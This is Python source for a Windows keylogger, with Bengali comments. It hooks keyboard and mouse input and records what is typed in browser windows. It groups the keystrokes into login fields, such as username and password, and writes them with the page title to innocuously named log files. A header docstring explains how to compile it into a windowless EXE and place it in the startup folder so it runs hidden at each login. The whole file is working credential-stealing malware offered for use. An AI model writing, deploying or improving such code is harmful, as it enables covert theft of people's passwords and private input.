"""
# Basic EXE
pyinstaller --onefile simple_keylogger.py

# Console window ছাড়া (background এ চলবে)
pyinstaller --onefile --noconsole simple_keylogger.py

# Custom icon সহ
pyinstaller --onefile --noconsole --icon=myicon.ico simple_keylogger.py
Type করো: shell:startup
এই folder এ তোর .exe copy করে রাখো

# অথবা EXE বানান
python -m PyInstaller --onefile --noconsole --hidden-import=pynput.keyboard --hidden-import=pynput.mouse system003.py
"""

from pynput import keyboard, mouse
from datetime import datetime
import os
import win32gui
import win32process
import psutil

LOG_FILE = "system001.txt"

class ImprovedLoginKeylogger:
    def __init__(self, log_file):
        self.log_file = log_file
        self.current_text = ""
        self.saved_fields = []
        self.current_window = ""
        self.realtime_log = "system002.txt"
        
    def get_active_window_info(self):
        try:
            hwnd = win32gui.GetForegroundWindow()
            window_title = win32gui.GetWindowText(hwnd)
            
            _, pid = win32process.GetWindowThreadProcessId(hwnd)
            process = psutil.Process(pid)
            process_name = process.name().lower()
            
            browsers = ['chrome.exe', 'firefox.exe', 'msedge.exe', 'brave.exe', 
                       'opera.exe', 'iexplore.exe']
            is_browser = any(browser in process_name for browser in browsers)
            
            return window_title, is_browser
        except:
            return "", False
    
    def write_realtime(self):
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        window_title, is_browser = self.get_active_window_info()
        
        with open(self.realtime_log, 'a', encoding='utf-8') as f:
            f.write(f"[{timestamp}] {window_title[:40]} | {self.current_text}\n")
            f.flush()
    
    def save_current_field(self):
        if len(self.current_text.strip()) > 0:
            self.saved_fields.append(self.current_text)
            self.current_text = ""
    
    def save_login_session(self):
        if len(self.saved_fields) >= 2:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            window_title, _ = self.get_active_window_info()
            
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(f"\n{'='*60}\n")
                f.write(f"Time: {timestamp}\n")
                f.write(f"Website: {window_title}\n")
                
                if len(self.saved_fields) >= 1:
                    f.write(f"Field 1: {self.saved_fields[0]}\n")
                if len(self.saved_fields) >= 2:
                    f.write(f"Field 2: {self.saved_fields[1]}\n")
                
                for i, field in enumerate(self.saved_fields[2:], start=3):
                    f.write(f"Field {i}: {field}\n")
                
                f.write(f"{'='*60}\n")
                f.flush()
            
            self.saved_fields = []
    
    def on_press(self, key):
        try:
            window_title, is_browser = self.get_active_window_info()
            
            if window_title != self.current_window:
                if self.current_text:
                    self.save_current_field()
                if self.saved_fields:
                    self.save_login_session()
                
                self.current_window = window_title
                self.current_text = ""
                self.saved_fields = []
            
            if not is_browser:
                return
            
            # Character add করার variable
            char_to_add = None
            
            # প্রথমে check করো character key কিনা
            if hasattr(key, 'char') and key.char is not None:
                char_to_add = key.char
            
            # না হলে special keys check করো
            elif hasattr(key, 'vk'):
                # Numpad keys (96-105 = numpad 0-9)
                if 96 <= key.vk <= 105:
                    char_to_add = str(key.vk - 96)
                # Numpad operators
                elif key.vk == 106:  # Multiply
                    char_to_add = '*'
                elif key.vk == 107:  # Add
                    char_to_add = '+'
                elif key.vk == 109:  # Subtract
                    char_to_add = '-'
                elif key.vk == 110:  # Decimal
                    char_to_add = '.'
                elif key.vk == 111:  # Divide
                    char_to_add = '/'
            
            # Special keys আলাদা handle
            if char_to_add is None:
                if key == keyboard.Key.space:
                    char_to_add = ' '
                elif key == keyboard.Key.backspace:
                    # Backspace - শেষের character মুছে দাও
                    if len(self.current_text) > 0:
                        self.current_text = self.current_text[:-1]
                        self.write_realtime()
                    return
                elif key == keyboard.Key.tab:
                    self.save_current_field()
                    return
                elif key == keyboard.Key.enter:
                    if self.current_text:
                        self.save_current_field()
                    self.save_login_session()
                    return
            
            # যদি কোনো character পাওয়া যায়, add করো
            if char_to_add is not None:
                self.current_text += char_to_add
                self.write_realtime()
                        
        except Exception as e:
            pass
    
    def on_click(self, x, y, button, pressed):
        if pressed:
            try:
                _, is_browser = self.get_active_window_info()
                if is_browser and self.current_text:
                    self.save_current_field()
            except:
                pass
    
    def start(self):
        keyboard_listener = keyboard.Listener(on_press=self.on_press)
        mouse_listener = mouse.Listener(on_click=self.on_click)
        
        keyboard_listener.start()
        mouse_listener.start()
        
        keyboard_listener.join()

if __name__ == "__main__":
    keylogger = ImprovedLoginKeylogger(LOG_FILE)
    keylogger.start()